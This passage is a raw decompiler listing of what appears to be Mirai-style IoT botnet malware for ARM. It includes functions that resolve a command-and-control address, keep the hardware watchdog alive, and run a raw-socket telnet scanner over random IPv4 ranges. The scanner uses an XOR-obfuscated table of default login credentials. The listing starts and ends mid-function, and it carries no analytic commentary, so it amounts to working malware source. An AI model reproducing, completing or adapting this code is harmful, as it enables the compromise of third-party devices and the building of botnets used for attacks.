  *(undefined4 *)(DAT_00015c34 + 0x15c28) = 0xffffffff;
  sleep(1);
  return;
}

// ---- recv_full @ 00015c38 ----

uint recv_full(uint param_1,int param_2,uint param_3)

{
  ssize_t sVar1;
  int *piVar2;
  int iVar3;
  uint uVar4;
  undefined4 local_b8;
  undefined4 uStack_b4;
  undefined4 local_b0;
  undefined4 uStack_ac;
  int aiStack_a8 [33];
  
  uVar4 = 0;
  do {
    sVar1 = recv(param_1,(void *)(param_2 + uVar4),param_3 - uVar4,0x4000);
    if (sVar1 < 1) {
      if (sVar1 == 0) {
        return uVar4;
      }
      piVar2 = __errno_location();
      if (*piVar2 != 4) {
        if (*piVar2 != 0xb) {
          return uVar4;
        }
        memset(aiStack_a8,0,0x80);
        aiStack_a8[param_1 >> 5] = 1 << (param_1 & 0x1f);
        local_b8 = 2;
        uStack_b4 = 0;
        local_b0 = 0;
        uStack_ac = 0;
        iVar3 = __select_time64(param_1 + 1,aiStack_a8,0,0,&local_b8);
        if (iVar3 < 1) {
          return uVar4;
        }
      }
    }
    else {
      uVar4 = uVar4 + sVar1;
    }
    if (param_3 <= uVar4) {
      return uVar4;
    }
  } while( true );
}

// ---- resolve_cnc_addr @ 00015d10 ----

void resolve_cnc_addr(void)

{
  undefined1 *puVar1;
  undefined4 uVar2;
  undefined2 *puVar3;
  in_addr_t iVar4;
  int extraout_r1;
  int iVar5;
  int iVar6;
  
  iVar5 = DAT_00015da4;
  puVar1 = (undefined1 *)resolv_lookup(DAT_00015da0 + 0x15d24);
  if (puVar1 != (undefined1 *)0x0) {
    iVar6 = *(int *)(puVar1 + 4);
    uVar2 = rand_next();
    __aeabi_uidivmod(uVar2,*puVar1);
    iVar5 = *(int *)(iVar5 + 0x15d2c + DAT_00015da8);
    *(undefined4 *)(iVar5 + 4) = *(undefined4 *)(iVar6 + extraout_r1 * 4);
    resolv_entries_free(puVar1);
    table_unlock_val(1);
    puVar3 = (undefined2 *)table_retrieve_val(1,0);
    *(undefined2 *)(iVar5 + 2) = *puVar3;
    table_lock_val(1);
    return;
  }
  iVar4 = inet_addr((char *)(DAT_00015dac + 0x15d90));
  *(in_addr_t *)(*(int *)(iVar5 + 0x15d2c + DAT_00015da8) + 4) = iVar4;
  return;
}

// ---- watchdog_maintain @ 00015db0 ----

void watchdog_maintain(void)

{
  __pid_t _Var1;
  char *pcVar2;
  int __fd;
  undefined4 local_14 [2];
  
  _Var1 = fork();
  *(__pid_t *)(DAT_00015e98 + 0x15dcc) = _Var1;
  if (0 < _Var1 || _Var1 == -1) {
    return;
  }
  local_14[0] = 1;
  table_unlock_val(0x18);
  table_unlock_val(0x19);
  pcVar2 = (char *)table_retrieve_val(0x18,0);
  __fd = open(pcVar2,2);
  if (__fd == -1) {
    pcVar2 = (char *)table_retrieve_val(0x19,0);
    __fd = open(pcVar2,2);
    if (__fd == -1) {
      table_lock_val(0x18);
      table_lock_val(0x19);
      exit(0);
    }
  }
  ioctl(__fd,0x80045704,local_14);
  do {
    ioctl(__fd,0x80045705,0);
    sleep(10);
  } while( true );
}

// ---- start_scanner @ 00015e9c ----

void start_scanner(void)

{
  uint __seed;
  
  sysconf(0x54);
  __seed = __time64(0);
  srand(__seed);
  rand();
  thinkphp_scanner();
  scanner_init();
  return;
}

// ---- rand_init @ 00015ec4 ----

void rand_init(void)

{
  undefined4 uVar1;
  uint uVar2;
  uint uVar3;
  uint *puVar4;
  
  uVar1 = __time64(0);
  puVar4 = (uint *)(DAT_00015f24 + 0x15ee4);
  *(undefined4 *)(DAT_00015f20 + 0x15ee0) = uVar1;
  uVar2 = getpid();
  uVar3 = getppid();
  *puVar4 = uVar2 ^ uVar3;
  uVar2 = clock();
  uVar3 = *puVar4;
  puVar4 = (uint *)(DAT_00015f2c + 0x15f14);
  *(uint *)(DAT_00015f28 + 0x15f0c) = uVar2;
  *puVar4 = uVar3 ^ uVar2;
  return;
}

// ---- rand_next @ 00015f30 ----

void rand_next(void)

{
  uint *puVar1;
  uint *puVar2;
  uint uVar3;
  uint uVar4;
  uint *puVar5;
  
  puVar2 = (uint *)(DAT_00015f88 + 0x15f48);
  puVar1 = (uint *)(DAT_00015f90 + 0x15f54);
  puVar5 = (uint *)(DAT_00015f94 + 0x15f58);
  uVar3 = *puVar2;
  uVar4 = *(uint *)(DAT_00015f8c + 0x15f4c);
  *(uint *)(DAT_00015f8c + 0x15f4c) = *puVar1;
  uVar4 = uVar4 ^ uVar4 << 0xb;
  *puVar1 = *puVar5;
  *puVar5 = uVar3;
  *puVar2 = uVar3 ^ uVar3 >> 0x13 ^ uVar4 ^ uVar4 >> 8;
  return;
}

// ---- rand_str @ 00015f98 ----

void rand_str(uint *param_1,int param_2)

{
  bool bVar1;
  int iVar2;
  uint *puVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint *puVar12;
  uint uVar13;
  uint *puVar14;
  
  if (param_2 < 1) {
    return;
  }
  uVar7 = *(uint *)(DAT_000160e4 + 0x15fb0);
  bVar1 = false;
  uVar8 = *(uint *)(DAT_000160ec + 0x15fc0);
  uVar6 = *(uint *)(DAT_000160e8 + 0x15fbc);
  uVar9 = *(uint *)(DAT_000160f0 + 0x15fe0);
  uVar10 = uVar9;
  uVar4 = uVar7;
  uVar11 = uVar6;
  uVar13 = uVar8;
  while( true ) {
    uVar5 = uVar4;
    uVar4 = uVar10;
    uVar10 = uVar11 ^ uVar11 << 0xb;
    if (param_2 < 4) {
      uVar10 = uVar11 ^ uVar11 << 0xb;
      if (param_2 == 1) {
        bVar1 = !bVar1;
        if (!bVar1) {
          uVar6 = uVar11;
          uVar8 = uVar13;
        }
        if (bVar1) {
          uVar4 = uVar9;
        }
        puVar14 = (uint *)(DAT_00016108 + 0x160b4);
        puVar3 = (uint *)(DAT_0001610c + 0x160b8);
        uVar6 = uVar6 ^ uVar6 << 0xb;
        puVar12 = (uint *)(DAT_00016110 + 0x160c0);
        if (!bVar1) {
          uVar7 = uVar5;
        }
        *(uint *)(DAT_00016104 + 0x160a0) = uVar7;
        *puVar14 = uVar8;
        uVar8 = uVar4 ^ uVar4 >> 0x13 ^ uVar6 ^ uVar6 >> 8;
        *puVar3 = uVar4;
        *(char *)param_1 = (char)uVar8;
        *puVar12 = uVar8;
        return;
      }
      param_2 = param_2 + -2;
      uVar10 = uVar4 ^ uVar4 >> 0x13 ^ uVar10 ^ uVar10 >> 8;
      *(short *)param_1 = (short)uVar10;
      param_1 = (uint *)((int)param_1 + 2);
    }
    else {
      param_2 = param_2 + -4;
      uVar10 = uVar4 ^ uVar4 >> 0x13 ^ uVar10 ^ uVar10 >> 8;
      *param_1 = uVar10;
      param_1 = param_1 + 1;
    }
    if (param_2 == 0) break;
    bVar1 = true;
    uVar11 = uVar13;
    uVar13 = uVar5;
  }
  *(uint *)(DAT_000160f4 + 0x16060) = uVar10;
  puVar3 = (uint *)(DAT_000160fc + 0x16074);
  *(uint *)(DAT_000160f8 + 0x16070) = uVar4;
  iVar2 = DAT_00016100;
  *puVar3 = uVar5;
  *(uint *)(iVar2 + 0x16084) = uVar13;
  return;
}

// ---- rand_alpha_str @ 00016114 ----

void rand_alpha_str(char *param_1,int param_2)

{
  char *pcVar1;
  undefined4 uVar2;
  uint *puVar3;
  int extraout_r1;
  uint uVar4;
  uint uVar5;
  char *pcVar6;
  uint *puVar7;
  uint *puVar8;
  uint *puVar9;
  uint uVar10;
  char acStack_48 [36];
  
  table_unlock_val(0x1d);
  pcVar1 = (char *)table_retrieve_val(0x1d,0);
  strcpy(acStack_48,pcVar1);
  if (param_2 != 0) {
    puVar9 = (uint *)(DAT_000161e4 + 0x16168);
    puVar8 = (uint *)(DAT_000161e8 + 0x1616c);
    puVar7 = (uint *)(DAT_000161ec + 0x16170);
    pcVar1 = param_1;
    do {
      puVar3 = (uint *)(DAT_000161f0 + 0x16180);
      uVar10 = *puVar8;
      uVar4 = *puVar9;
      *puVar8 = *puVar7;
      uVar5 = *puVar3;
      uVar4 = uVar4 ^ uVar4 << 0xb;
      *puVar7 = uVar5;
      *puVar9 = uVar10;
      uVar4 = uVar5 ^ uVar5 >> 0x13 ^ uVar4 ^ uVar4 >> 8;
      *puVar3 = uVar4;
      uVar2 = util_strlen(acStack_48);
      __aeabi_uidivmod(uVar4,uVar2);
      pcVar6 = pcVar1 + 1;
      *pcVar1 = acStack_48[extraout_r1];
      pcVar1 = pcVar6;
    } while (param_1 + (param_2 - (int)pcVar6) != (char *)0x0);
  }
  table_lock_val(0x1d);
  return;
}

// ---- resolv_lookup @ 000161f4 ----

byte * resolv_lookup(char *param_1)

{
  char cVar1;
  byte bVar2;
  uint16_t uVar3;
  uint16_t uVar4;
  byte *pbVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  ssize_t sVar11;
  uint uVar12;
  uint uVar13;
  char cVar14;
  byte *pbVar15;
  char *pcVar16;
  undefined2 *puVar17;
  uint uVar18;
  char *pcVar19;
  short sVar21;
  char *pcVar22;
  undefined4 uVar23;
  byte *pbVar24;
  uint uVar25;
  byte abStackY_c828 [46912];
  char *local_10d4;
  sockaddr local_10b8;
  uint auStack_10a8 [32];
  undefined2 local_1028;
  uint16_t local_1026;
  uint16_t local_1024;
  char local_101c;
  undefined2 local_101b;
  uint16_t auStack_1019 [1016];
  ushort local_828 [3];
  uint16_t local_822;
  char acStack_81c [5];
  byte abStack_817 [2035];
  char *pcVar20;
  
  pbVar5 = (byte *)calloc(1,8);
  iVar6 = util_strlen(param_1);
  if (iVar6 < 0) {
    puVar17 = &local_101b;
  }
  else {
    pcVar22 = &local_101c;
    cVar14 = '\0';
    pcVar16 = (char *)&local_101b;
    pcVar20 = param_1;
    do {
      pcVar19 = pcVar20 + 1;
      cVar1 = *pcVar20;
      if (cVar1 == '\0' || cVar1 == '.') {
        *pcVar22 = cVar14;
        pcVar22 = pcVar16;
        cVar14 = '\0';
      }
      else {
        *pcVar16 = cVar1;
        cVar14 = cVar14 + '\x01';
      }
      pcVar16 = pcVar16 + 1;
      pcVar20 = pcVar19;
    } while (param_1 + iVar6 + 1 != pcVar19);
    puVar17 = (undefined2 *)((int)auStack_1019 + iVar6 + -1);
  }
  local_10d4 = &local_101c;
  *(undefined1 *)puVar17 = 0;
  iVar6 = util_strlen(local_10d4);
  local_10b8.sa_family = 0;
  local_10b8.sa_data[0] = '\0';
  local_10b8.sa_data[1] = '\0';
  local_10b8.sa_data[2] = '\0';
  local_10b8.sa_data[3] = '\0';
  local_10b8.sa_data[4] = '\0';
  local_10b8.sa_data[5] = '\0';
  local_10b8.sa_data[6] = '\0';
  local_10b8.sa_data[7] = '\0';
  local_10b8.sa_data[8] = '\0';
  local_10b8.sa_data[9] = '\0';
  local_10b8.sa_data[10] = '\0';
  local_10b8.sa_data[0xb] = '\0';
  local_10b8.sa_data[0xc] = '\0';
  local_10b8.sa_data[0xd] = '\0';
  iVar7 = util_strlen(local_10d4);
  uVar8 = rand_next();
  uVar9 = (uint)((ulonglong)uVar8 * 0x800080008001 >> 0x2f);
  util_zero(&local_10b8,0x10,(int)((ulonglong)uVar8 * 0x80008001));
  local_10b8.sa_family = 2;
  local_10b8.sa_data._2_4_ = htonl(0x1010101);
  uVar3 = htons(0x35);
  local_1028 = (undefined2)uVar9;
  local_10b8.sa_data._0_2_ = uVar3;
  local_1026 = htons(0x100);
  local_1024 = htons(1);
  uVar3 = htons(1);
  *(uint16_t *)(local_10d4 + iVar6 + 1) = uVar3;
  uVar3 = htons(1);
  *(uint16_t *)((int)auStack_1019 + iVar6) = uVar3;
  iVar6 = 3;
  do {
    while (uVar8 = socket(2,2,0), uVar8 == 0xffffffff) {
      sleep(1);
      iVar6 = iVar6 + -1;
      if (iVar6 == 0) {
LAB_00016490:
        close(uVar8);
        if (*pbVar5 != 0) {
          return pbVar5;
        }
        if (*(int *)(pbVar5 + 4) != 0) {
          free();
        }
        free(pbVar5);
        return (byte *)0x0;
      }
    }
    iVar10 = connect(uVar8,&local_10b8,0x10);
    if ((iVar10 == -1) || (sVar11 = send(uVar8,&local_1028,iVar7 + 0x11,0x4000), sVar11 == -1)) {
      sleep(1);
    }
    else {
      uVar12 = fcntl(3,uVar8,0);
      fcntl(4,uVar8,uVar12 | 0x800);
      memset(auStack_10a8,0,0x80);
      auStack_10a8[uVar8 >> 5] = 1 << (uVar8 & 0x1f);
      iVar10 = __select_time64(uVar8 + 1,auStack_10a8,0);
      if (iVar10 == -1) goto LAB_00016490;
      if (iVar10 != 0) {
        uVar12 = auStack_10a8[uVar8 >> 5] >> (uVar8 & 0x1f) & 1;
        if (uVar12 == 0) goto LAB_00016490;
        uVar13 = recvfrom(uVar8,local_828,0x800,0x4000,(sockaddr *)0x0,(socklen_t *)0x0);
        iVar10 = util_strlen(local_10d4);
        if (iVar10 + 0x11U <= uVar13) {
          local_10d4 = acStack_81c;
          iVar10 = util_strlen(local_10d4);
          if (((uint)local_828[0] == (uVar9 & 0xffff)) && (local_822 != 0)) {
            uVar3 = ntohs(local_822);
            sVar21 = uVar3 - 1;
            if (uVar3 != 0) {
              pbVar24 = abStack_817 + iVar10;
              do {
                uVar13 = (uint)*pbVar24;
                uVar9 = uVar12;
                if (uVar13 != 0) {
                  uVar9 = 1;
                  pbVar15 = pbVar24;
                  uVar18 = 0;
                  do {
                    while (uVar13 < 0xc0) {
                      uVar13 = (uint)pbVar15[1];
                      pbVar15 = pbVar15 + 1;
                      if (uVar18 == 0) {
                        uVar9 = uVar9 + 1;
                      }
                      if (uVar13 == 0) goto LAB_00016588;
                    }
                    pbVar15 = (byte *)((int)local_828 + (uint)pbVar15[1] + uVar13 * 0x100 + -0xc000)
                    ;
                    uVar13 = (uint)*pbVar15;
                    uVar18 = uVar12;
                  } while (uVar13 != 0);
LAB_00016588:
                  if (uVar18 == 1) {
                    uVar9 = uVar9 + 1;
                  }
                }
                uVar3 = *(uint16_t *)(pbVar24 + uVar9);
                uVar4 = htons(1);
                if ((uVar3 == uVar4) &&
                   (uVar3 = *(uint16_t *)(pbVar24 + uVar9 + 2), uVar4 = htons(1), uVar3 == uVar4)) {
                  uVar3 = ntohs(*(uint16_t *)(pbVar24 + uVar9 + 8));
                  if (uVar3 == 4) {
                    uVar23 = *(undefined4 *)(pbVar24 + uVar9 + 10);
                    bVar2 = *pbVar5;
                    iVar7 = bVar2 + 1;
                    iVar6 = realloc(*(undefined4 *)(pbVar5 + 4),iVar7 * 4);
                    *(undefined4 *)(iVar6 + (uint)bVar2 * 4) = uVar23;
                    *pbVar5 = (byte)iVar7;
                    *(int *)(pbVar5 + 4) = iVar6;
                  }
                  uVar3 = ntohs(*(uint16_t *)(pbVar24 + uVar9 + 8));
                  uVar13 = (uint)uVar3;
                }
                else {
                  uVar18 = (uint)pbVar24[uVar9 + 10];
                  uVar13 = uVar12;
                  if (uVar18 != 0) {
                    uVar13 = 1;
                    pbVar15 = pbVar24 + uVar9 + 10;
                    uVar25 = 0;
                    do {
                      while (uVar18 < 0xc0) {
                        uVar18 = (uint)pbVar15[1];
                        pbVar15 = pbVar15 + 1;
                        if (uVar25 == 0) {
                          uVar13 = uVar13 + 1;
                        }
                        if (uVar18 == 0) goto LAB_0001660c;
                      }
                      pbVar15 = (byte *)((int)local_828 +
                                        (uint)pbVar15[1] + uVar18 * 0x100 + -0xc000);
                      uVar18 = (uint)*pbVar15;
                      uVar25 = uVar12;
                    } while (uVar18 != 0);
LAB_0001660c:
                    if (uVar25 == 1) {
                      uVar13 = uVar13 + 1;
                    }
                  }
                }
                pbVar24 = pbVar24 + uVar9 + 10 + uVar13;
                sVar21 = sVar21 + -1;
              } while (sVar21 != -1);
            }
            goto LAB_00016490;
          }
        }
      }
    }
    if (iVar6 == 1) goto LAB_00016490;
    iVar6 = iVar6 + -1;
    close(uVar8);
  } while( true );
}

// ---- resolv_entries_free @ 000166dc ----

void resolv_entries_free(int param_1)

{
  if (param_1 == 0) {
    return;
  }
  if (*(int *)(param_1 + 4) != 0) {
    free();
  }
  free(param_1);
  return;
}

// ---- setup_connection.constprop.0 @ 00016704 ----

void setup_connection_constprop_0(int param_1)

{
  int iVar1;
  uint uVar2;
  sockaddr local_28;
  
  local_28.sa_family = 0;
  local_28.sa_data[0] = '\0';
  local_28.sa_data[1] = '\0';
  local_28.sa_data[2] = '\0';
  local_28.sa_data[3] = '\0';
  local_28.sa_data[4] = '\0';
  local_28.sa_data[5] = '\0';
  local_28.sa_data[6] = '\0';
  local_28.sa_data[7] = '\0';
  local_28.sa_data[8] = '\0';
  local_28.sa_data[9] = '\0';
  local_28.sa_data[10] = '\0';
  local_28.sa_data[0xb] = '\0';
  local_28.sa_data[0xc] = '\0';
  local_28.sa_data[0xd] = '\0';
  iVar1 = socket(2,1,0);
  *(int *)(param_1 + 4) = iVar1;
  if (iVar1 != -1) {
    *(undefined4 *)(param_1 + 0x18) = 0;
    util_zero(param_1 + 0x1c,0x100);
    iVar1 = *(int *)(param_1 + 4);
    uVar2 = fcntl(iVar1,3,0);
    fcntl(iVar1,4,uVar2 | 0x800);
    local_28.sa_data._2_4_ = *(undefined4 *)(param_1 + 0x10);
    local_28.sa_data._0_2_ = *(undefined2 *)(param_1 + 0x14);
    local_28.sa_family = 2;
    *(undefined4 *)(param_1 + 8) = *(undefined4 *)(DAT_000167bc + 0x1678c);
    *(undefined4 *)(param_1 + 0xc) = 1;
    connect(*(int *)(param_1 + 4),&local_28,0x10);
  }
  return;
}

// ---- add_auth_entry @ 000167c0 ----

void add_auth_entry(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  short sVar1;
  int iVar2;
  uint uVar3;
  uint *puVar4;
  int iVar5;
  uint *puVar6;
  uint uVar7;
  int iVar8;
  uint *puVar9;
  int *piVar10;
  int *piVar11;
  int iVar12;
  
  piVar10 = (int *)(DAT_000169d4 + 0x167dc);
  piVar11 = (int *)(DAT_000169d8 + 0x167e4);
  iVar2 = realloc(*piVar11,(*piVar10 + 1) * 0x10,param_3,param_4,param_4);
  *piVar11 = iVar2;
  iVar12 = *piVar10;
  uVar3 = util_strlen(param_1);
  puVar4 = (uint *)malloc(uVar3 + 1);
  util_memcpy(puVar4,param_1,uVar3 + 1);
  if (0 < (int)uVar3) {
    if (uVar3 - 1 < 3) {
      uVar7 = 0;
    }
    else {
      puVar9 = puVar4;
      do {
        puVar6 = puVar9 + 1;
        *puVar9 = *puVar9 ^ 0x54545454;
        puVar9 = puVar6;
      } while (puVar6 != (uint *)((int)puVar4 + (uVar3 & 0xfffffffc)));
      uVar7 = uVar3 & 0xfffffffc;
      if (uVar3 == uVar7) goto LAB_000168a8;
    }
    *(byte *)((int)puVar4 + uVar7) = *(byte *)((int)puVar4 + uVar7) ^ 0x54;
    iVar5 = uVar7 + 1;
    if (iVar5 < (int)uVar3) {
      iVar8 = uVar7 + 2;
      *(byte *)((int)puVar4 + iVar5) = *(byte *)((int)puVar4 + iVar5) ^ 0x54;
      if (iVar8 < (int)uVar3) {
        *(byte *)((int)puVar4 + iVar8) = *(byte *)((int)puVar4 + iVar8) ^ 0x54;
      }
    }
  }
LAB_000168a8:
  iVar5 = DAT_000169e0;
  piVar10 = (int *)(DAT_000169dc + 0x168bc);
  *(uint **)(iVar2 + iVar12 * 0x10) = puVar4;
  iVar2 = *piVar10 + *(int *)(iVar5 + 0x168c4) * 0x10;
  *(char *)(iVar2 + 0xc) = (char)uVar3;
  uVar3 = util_strlen(param_2);
  puVar4 = (uint *)malloc(uVar3 + 1);
  util_memcpy(puVar4,param_2,uVar3 + 1);
  if (0 < (int)uVar3) {
    if (uVar3 - 1 < 3) {
      uVar7 = 0;
    }
    else {
      puVar9 = puVar4;
      do {
        puVar6 = puVar9 + 1;
        *puVar9 = *puVar9 ^ 0x54545454;
        puVar9 = puVar6;
      } while (puVar6 != (uint *)((int)puVar4 + (uVar3 & 0xfffffffc)));
      uVar7 = uVar3 & 0xfffffffc;
      if (uVar7 == uVar3) goto LAB_00016974;
    }
    *(byte *)((int)puVar4 + uVar7) = *(byte *)((int)puVar4 + uVar7) ^ 0x54;
    iVar12 = uVar7 + 1;
    if (iVar12 < (int)uVar3) {
      iVar5 = uVar7 + 2;
      *(byte *)((int)puVar4 + iVar12) = *(byte *)((int)puVar4 + iVar12) ^ 0x54;
      if (iVar5 < (int)uVar3) {
        *(byte *)((int)puVar4 + iVar5) = *(byte *)((int)puVar4 + iVar5) ^ 0x54;
      }
    }
  }
LAB_00016974:
  iVar12 = DAT_000169ec;
  piVar10 = (int *)(DAT_000169e4 + 0x16984);
  piVar11 = (int *)(DAT_000169e8 + 0x1698c);
  *(uint **)(iVar2 + 4) = puVar4;
  iVar5 = *piVar10;
  iVar2 = *piVar11 + iVar5 * 0x10;
  *piVar10 = iVar5 + 1;
  sVar1 = *(short *)(iVar12 + 0x16994);
  *(short *)(iVar2 + 8) = sVar1;
  sVar1 = sVar1 + (short)param_3;
  *(char *)(iVar2 + 0xd) = (char)uVar3;
  *(short *)(iVar2 + 10) = sVar1;
  *(short *)(iVar12 + 0x16994) = sVar1;
  return;
}

// ---- scanner_init @ 000169f0 ----
void scanner_init(void)

{
  bool bVar1;
  uint uVar2;
  bool bVar3;
  bool bVar4;
  bool bVar5;
  bool bVar6;
  bool bVar7;
  bool bVar8;
  bool bVar9;
  bool bVar10;
  bool bVar11;
  bool bVar12;
  bool bVar13;
  bool bVar14;
  uint16_t __netshort;
  uint16_t uVar15;
  undefined2 uVar16;
  uint16_t uVar17;
  __pid_t _Var18;
  int iVar19;
  undefined4 uVar20;
  void *pvVar21;
  void *pvVar22;
  uint uVar23;
  int *piVar24;
  ssize_t sVar25;
  uint32_t uVar26;
  uint uVar27;
  char *pcVar28;
  int *piVar29;
  undefined1 *puVar30;
  undefined4 uVar31;
  byte bVar32;
  uint extraout_r1;
  int *piVar33;
  byte *pbVar34;
  undefined4 *puVar35;
  int extraout_r1_00;
  int *piVar36;
  char cVar37;
  char cVar38;
  byte bVar39;
  int *piVar40;
  int *piVar41;
  int *piVar42;
  undefined4 *puVar43;
  int *piVar44;
  void *pvVar45;
  int iVar46;
  char *pcVar47;
  int iVar48;
  int *piVar49;
  int iVar50;
  int iVar51;
  bool bVar52;
  uint uVar53;
  uint uVar54;
  int *__buf;
  uint uVar55;
  bool bVar56;
  bool bVar57;
  bool bVar58;
  uint uVar59;
  uint uVar60;
  int iVar61;
  bool bVar62;
  uint uVar63;
  size_t *psVar64;
  uint uVar65;
  bool bVar66;
  bool bVar67;
  bool bVar68;
  int local_770;
  uint local_768;
  uint local_760;
  uint local_758;
  uint local_754;
  uint local_750;
  uint local_73c;
  uint local_710;
  undefined1 local_6c3;
  undefined2 local_6c2;
  int local_6c0;
  int local_6bc [6];
  sockaddr local_6a4;
  sockaddr local_694 [8];
  sockaddr local_614;
  int local_604;
  uint16_t local_600;
  uint16_t local_5fe;
  uint32_t local_5f8;
  byte local_5f3;
  
  iVar48 = DAT_00017328 + 0x16a08;
  _Var18 = fork();
  **(__pid_t **)(iVar48 + DAT_0001732c) = _Var18;
  if (0 < _Var18 || _Var18 == -1) {
    return;
  }
  iVar19 = util_local_addr();
  piVar40 = *(int **)(iVar48 + DAT_00017330);
  *piVar40 = iVar19;
  rand_init();
  uVar20 = __time64(0);
  *(undefined4 *)(DAT_00017334 + 0x16a70) = uVar20;
  pvVar21 = calloc(0x100,0x120);
  piVar41 = *(int **)(iVar48 + DAT_00017338);
  *piVar41 = (int)pvVar21;
  pvVar45 = pvVar21;
  do {
    *(undefined4 *)((int)pvVar45 + 0xc) = 0;
    pvVar22 = (void *)((int)pvVar45 + 0x120);
    *(undefined4 *)((int)pvVar45 + 4) = 0xffffffff;
    pvVar45 = pvVar22;
  } while ((void *)((int)pvVar21 + 0x12000) != pvVar22);
  local_6c0 = 0x100;
  iVar19 = socket(2,3,6);
  piVar49 = *(int **)(iVar48 + DAT_0001733c);
  *piVar49 = iVar19;
  uVar23 = fcntl(iVar19,3,0);
  fcntl(iVar19,4,uVar23 | 0x800);
  local_6c0 = 1;
  iVar48 = setsockopt(*piVar49,0,3,&local_6c0,4);
  if (iVar48 != 0) {
    close(*piVar49);
  }
  do {
    __netshort = rand_next();
    uVar15 = ntohs(__netshort);
    iVar19 = DAT_00017348;
    iVar48 = DAT_00017340;
  } while (uVar15 < 0x400);
  iVar51 = DAT_00017344 + 0x16b70;
  *(undefined1 *)(DAT_00017340 + 0x16b5c) = 0x45;
  iVar19 = iVar19 + 0x16b78;
  uVar15 = htons(0x28);
  *(uint16_t *)(iVar48 + 0x16b5e) = uVar15;
  uVar16 = rand_next();
  *(undefined2 *)(iVar48 + 0x16b60) = uVar16;
  *(undefined2 *)(iVar48 + 0x16b64) = 0x640;
  uVar15 = htons(0x17);
  *(uint16_t *)(iVar48 + 0x16b70) = __netshort;
  *(uint16_t *)(iVar48 + 0x16b72) = uVar15;
  iVar50 = DAT_0001734c;
  *(byte *)(iVar48 + 0x16b7c) = *(byte *)(iVar48 + 0x16b7c) & 0xf | 0x50;
  uVar16 = rand_next();
  iVar50 = iVar50 + 0x16bc0;
  *(undefined2 *)(iVar48 + 0x16b7e) = uVar16;
  *(byte *)(iVar48 + 0x16b7d) = *(byte *)(iVar48 + 0x16b7d) | 2;
  iVar48 = DAT_00017350;
  add_auth_entry(iVar51,iVar50,7);
  add_auth_entry(iVar51,iVar51,0xe);
  iVar48 = iVar48 + 0x16c04;
  add_auth_entry(iVar51,DAT_00017354 + 0x16c00,0xd);
  iVar61 = DAT_0001735c;
  add_auth_entry(iVar51,DAT_00017358 + 0x16c18,0xf);
  iVar61 = iVar61 + 0x16c34;
  add_auth_entry(iVar51,DAT_00017360 + 0x16c30,0xf);
  add_auth_entry(iVar51,DAT_00017364 + 0x16c48,0xf);
  add_auth_entry(iVar19,DAT_00017368 + 0x16c5c,10);
  add_auth_entry(iVar19,DAT_0001736c + 0x16c70,9);
  add_auth_entry(iVar19,DAT_00017370 + 0x16c84,10);
  add_auth_entry(iVar19,iVar48,9);
  add_auth_entry(iVar19,DAT_00017374 + 0x16ca8,0xc);
  add_auth_entry(iVar19,DAT_00017378 + 0x16cbc,9);
  add_auth_entry(iVar19,iVar51,0xb);
  iVar51 = DAT_00017380;
  add_auth_entry(iVar19,DAT_0001737c + 0x16ce0,0x10);
  iVar51 = iVar51 + 0x16cfc;
  add_auth_entry(iVar19,DAT_00017384 + 0x16cf8,0xf);
  add_auth_entry(iVar19,DAT_00017388 + 0x16d10,10);
  add_auth_entry(iVar19,DAT_0001738c + 0x16d24,0xb);
  add_auth_entry(iVar19,DAT_00017390 + 0x16d38,0xd);
  iVar46 = DAT_00017398;
  add_auth_entry(iVar19,DAT_00017394 + 0x16d4c,0xc);
  add_auth_entry(iVar61,iVar50,5);
  add_auth_entry(iVar61,iVar61,10);
  add_auth_entry(iVar61,DAT_0001739c + 0x16d84,10);
  add_auth_entry(iVar61,iVar46 + 0x16d80,0xb);
  add_auth_entry(iVar51,iVar50,4);
  add_auth_entry(iVar51,iVar51,8);
  add_auth_entry(iVar51,iVar46 + 0x16d80,10);
  add_auth_entry(iVar48,iVar50,5);
  add_auth_entry(iVar48,iVar48,10);
  add_auth_entry(iVar48,DAT_000173a0 + 0x16dfc,9);
  add_auth_entry(iVar48,DAT_000173a4 + 0x16e1c,0xe);
  add_auth_entry(iVar48,DAT_000173a8 + 0x16e34,0xf);
  piVar42 = (int *)(DAT_000173b0 + 0x16e50);
  add_auth_entry(DAT_000173ac + 0x16e48,DAT_000173ac + 0x16e48,0xf);
  add_auth_entry(DAT_000173b8 + 0x16e6c,DAT_000173b4 + 0x16e68,0xd);
  add_auth_entry(DAT_000173bc + 0x16e80,iVar50,6);
  add_auth_entry(DAT_000173c0 + 0x16e94,DAT_000173c0 + 0x16e94,8);
  add_auth_entry(DAT_000173c4 + 0x16ec8,iVar50,3);
  do {
    iVar48 = *piVar42;
    if (iVar48 != local_770) {
      local_6c0 = 0;
      do {
        local_614.sa_family = 0;
        local_614.sa_data[0] = '\0';
        local_614.sa_data[1] = '\0';
        local_614.sa_data[2] = '\0';
        local_614.sa_data[3] = '\0';
        local_614.sa_data[4] = '\0';
        local_614.sa_data[5] = '\0';
        local_614.sa_data[7] = '\0';
        local_614.sa_data[10] = '\0';
        local_614.sa_data[0xb] = '\0';
        local_614.sa_data[0xc] = '\0';
        local_614.sa_data[0xd] = '\0';
        uVar16 = rand_next();
        iVar19 = DAT_000173e0;
        iVar50 = *piVar40;
        *(undefined2 *)(DAT_000173e0 + 0x17450) = uVar16;
        *(int *)(iVar19 + 0x17458) = iVar50;
LAB_00017454:
        do {
          uVar23 = rand_next();
          iVar19 = DAT_000173e4;
          uVar53 = uVar23 & 0xff;
        } while (uVar53 == 0 || uVar53 == 0x7f);
        bVar68 = false;
        if (uVar53 < 0x39) {
          if (uVar53 < 0x1c) {
            if (uVar53 - 3 < 0x18) {
              uVar27 = 0x6608cc8 >> uVar53;
              goto joined_r0x00017fd4;
            }
          }
          else {
            uVar27 = 0x18600027 >> (uVar53 - 0x1c & 0xff);
joined_r0x00017fd4:
            if ((uVar27 & 1) != 0) goto LAB_00017454;
          }
          uVar27 = (uVar23 << 0x10) >> 0x18;
          bVar3 = uVar27 == 0x50;
          bVar4 = uVar27 == 0x62;
          bVar57 = uVar27 == 0x9a;
        }
        else {
          if ((uVar53 == 0x89) || ((uVar53 + 0x2a & 0xff) < 2)) goto LAB_00017454;
          uVar27 = (uVar23 << 0x10) >> 0x18;
          bVar68 = uVar53 == 0xc0;
          if (uVar27 == 0xa8 && bVar68) goto LAB_00017454;
          bVar3 = uVar27 == 0x50;
